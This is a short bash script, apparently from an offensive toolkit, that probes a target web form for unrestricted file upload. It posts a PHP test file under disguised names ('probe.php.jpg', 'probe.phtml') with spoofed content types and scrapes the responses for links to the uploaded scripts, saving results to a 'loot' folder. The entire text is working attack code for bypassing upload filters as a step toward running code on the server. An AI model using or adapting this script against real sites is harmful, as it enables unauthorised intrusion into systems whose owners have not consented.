#!/usr/bin/env bash
set -u; U=${1:?url}; F=${2:-file}; L=${WY_LOOT:-${WY_T:-/tmp/delen}/loot}; mkdir -p "$L"
X=$L/probe.php; printf '<?php echo 7*7; ?>' > "$X"; cp "$X" "$L/probe.php.jpg"; cp "$X" "$L/probe.phtml"
for f in "$X" "$L/probe.php.jpg" "$L/probe.phtml"; do
  for ct in "application/x-php" "image/jpeg" "text/plain"; do
    R=$(curl -sk -m 30 -F "$F=@$f;type=$ct" -w '\n%{http_code}/%{size_download}' "$U")
    echo "$(basename "$f") $ct -> ${R##*$'\n'}"; grep -oiE 'https?://[^"'"'"' ]+\.(php|phtml)' <<< "$R" | head -2
  done
done
